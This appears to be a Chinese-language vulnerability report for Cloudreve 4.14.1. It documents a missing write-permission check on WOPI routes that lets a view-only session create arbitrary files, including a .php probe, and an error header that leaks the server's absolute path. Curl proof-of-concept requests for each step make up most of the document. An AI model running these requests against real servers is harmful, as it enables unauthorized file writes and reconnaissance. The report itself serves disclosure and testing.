# Cloudreve 4.14.1 WOPI 写路由缺写权限校验（view 会话 → PUT_RELATIVE 任意命名写 + 绝对路径泄露）

## 0. 结论一句话
WOPI 路由组只做了「会话有效 + fileId 匹配」，没做「动作是否为 edit」；`WopiWriteAccess()` 定义了但全仓无挂载点，
`preferred_action` 也不入库。所以一个 `preferred_action=view` 的 viewer 会话就能走写路由建文件。

同时 `X-WOPI-SuggestedTarget` 过长会让本地驱动把物理文件名拼进错误，响应头 `x-wopi-servererror` 直接吐服务器绝对路径。

## 1. 源码判据（cloudreve-4.14.1）
`routers/router.go`（WOPI 组）：
```go
noAuth := r.Group(constants.APIPrefix)
wopi := noAuth.Group("file/wopi", middleware.HashID(hashid.FileID), middleware.ViewerSessionValidation())
{
    wopi.GET(":id", controllers.CheckFileInfo)
    wopi.GET(":id/contents", controllers.GetFile)
    wopi.POST(":id/contents", controllers.PutFile)   // 写
    wopi.POST(":id", controllers.ModifyFile)          // PUT_RELATIVE 走这里
}
```
`middleware/wopi.go:16`：
```go
// WopiWriteAccess validates if write access is obtained.
func WopiWriteAccess() gin.HandlerFunc {
    return func(c *gin.Context) {
        session := c.MustGet(wopi.WopiSessionCtx).(*wopi.SessionCache)
        if session.Action != wopi.ActionEdit {
            c.Status(http.StatusNotFound)
            c.Header(wopi.ServerErrorHeader, "read-only access")
            c.Abort()
            return
        }
        c.Next()
    }
}
```
`grep -rn WopiWriteAccess .` → 只有定义，**没有任何路由挂载**。`ViewerSessionValidation()` 只校验 token、用户、fileId、viewer 是否可用，不校验动作。
`service/explorer/viewer.go` 的 `ModifyFile` 直接读 `X-WOPI-Override` / `X-WOPI-SuggestedTarget`，不比对 `preferred_action`。

默认本地存储策略（inventory/migration.go、service/admin/policy.go）：
- `DirNameRule = util.DataPath("uploads/{uid}/{path}")`
- `FileNameRule = "{uid}_{randomkey8}_{originname}"`
- `generateSavePath = path.Join(path.Clean(dirRule), nameRule)` → 绝对路径
- `validateExtension` 在 `policy.Settings.FileType` 为空时放行全部扩展（含 .php）

## 2. 复现步骤（普通用户即可）

### 2.1 登录取 token
```bash
curl -s -X POST "https://<target>/api/v4/session/token" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<账号邮箱>","password":"<口令>"}'
# 200 {"code":0,"data":{"token":{"access_token":"<T1>"},"user":{"id":"<uid>","group":{"permission":"hAg="}}}}
```

### 2.2 用内置非 WOPI viewer 建 view 会话
```bash
curl -s -X PUT "https://<target>/api/v4/file/viewerSession" \
  -H "Authorization: Bearer <T1>" -H 'Content-Type: application/json' \
  -d '{"uri":"cloudreve://my/<自己的文件>","viewer_id":"monaco","preferred_action":"view"}'
# 200 {"code":0,"data":{"session":{"access_token":"<T2>", ...}}}
# 关键：preferred_action=view，且 monaco 不是 WOPI viewer
```

### 2.3 看 WOPI 信息（判定能否写）
```bash
curl -s "https://<target>/api/v4/file/wopi/<fileId>?access_token=<T2>"
# 200 {"BaseFileName":"...","UserCanWrite":true,"UserCanNotWriteRelative":false,...}
```

### 2.4 用 view 会话真实写文件
```bash
curl -s -D- -X POST "https://<target>/api/v4/file/wopi/<fileId>?access_token=<T2>" \
  -H 'X-WOPI-Override: PUT_RELATIVE' \
  -H 'X-WOPI-SuggestedTarget: proof_pv1.txt' \
  -H 'Content-Type: text/plain' --data-binary '0123456789abcdef'
# HTTP/2 200
# x-wopi-itemversion: <ver>
# {"Name":"proof_pv1.txt","Url":""}
```

回读确认：
```bash
curl -s "https://<target>/api/v4/file?uri=cloudreve://my" -H "Authorization: Bearer <T1>"
# 列表中出现 proof_pv1.txt，size=16，entity=<ver>
```

### 2.5 扩展名不拦（.php 也放行）
```bash
curl -s -X POST "https://<target>/api/v4/file/wopi/<fileId>?access_token=<T2>" \
  -H 'X-WOPI-Override: PUT_RELATIVE' \
  -H 'X-WOPI-SuggestedTarget: proof_probe.php' \
  -H 'Content-Type: text/plain' --data-binary '<?php echo 1;?>'
# 200 {"Name":"proof_probe.php","Url":""}
```

### 2.6 绝对路径泄露
```bash
# 251 个 a + .txt：虚拟名 255 字节（<256 通过 dbfs 校验），物理名 = uid_随机8_原名 超 NAME_MAX
curl -s -D- -X POST "https://<target>/api/v4/file/wopi/<fileId>?access_token=<T2>" \
  -H 'X-WOPI-Override: PUT_RELATIVE' \
  -H 'X-WOPI-SuggestedTarget: aaaa...(共 251 个 a).txt' \
  -H 'Content-Type: text/plain' --data-binary 'x'
# HTTP/2 500
# x-wopi-servererror: failed to update file: failed to upload new entity:
#   Failed to upload file: open /www/wwwroot/<site>/data/uploads/<uid>/<uid>_<rand8>_aaaa....txt: file name too long
```
子目录版本先建目录再写，同样回显 `.../data/uploads/<uid>/<subdir>/<uid>_<rand8>_....txt`。

## 3. 边界（阴性对照，必须一起测）
```bash
# 目录穿越无效：path.Join / url.URL.JoinPath 会归一化
X-WOPI-SuggestedTarget: ../../proof_pv2.txt
X-WOPI-SuggestedTarget: ../../../../../../../proof_pv3.txt
# 返回 200，但落点仍在 /my 根，未跨用户/跨文件系统
```
- 写原语被限制在**本人**虚拟 FS 内（fileId 必须等于 session.FileID，否则 403 invalid file）。
- 默认策略落盘在 `data/uploads/{uid}/`，不在 webroot；实测 `GET /data/uploads/<uid>/` 返回 Cloudreve SPA（Go 后端 catch-all），不是静态目录也不是 php-fpm → 不构成直接代码执行。
- 只有在策略改配到 nginx 静态目录/可解析目录，或另有包含点时才升级为 RCE。

## 4. 判据速查
| 检查 | 成立表现 |
|---|---|
| 写权限校验缺失 | `UserCanWrite:true` 且 view 会话 PUT_RELATIVE 返回 200 且列表可见 |
| 动作未校验 | `preferred_action=view` / 非 WOPI viewer 依然能写 |
| 扩展名白名单 | `.php` 写入 200 |
| 路径泄露 | 超长名 500，`x-wopi-servererror` 含 `open /...` 绝对路径 |
| 不可越界 | `../` 被归一化，落点仍在本人根 |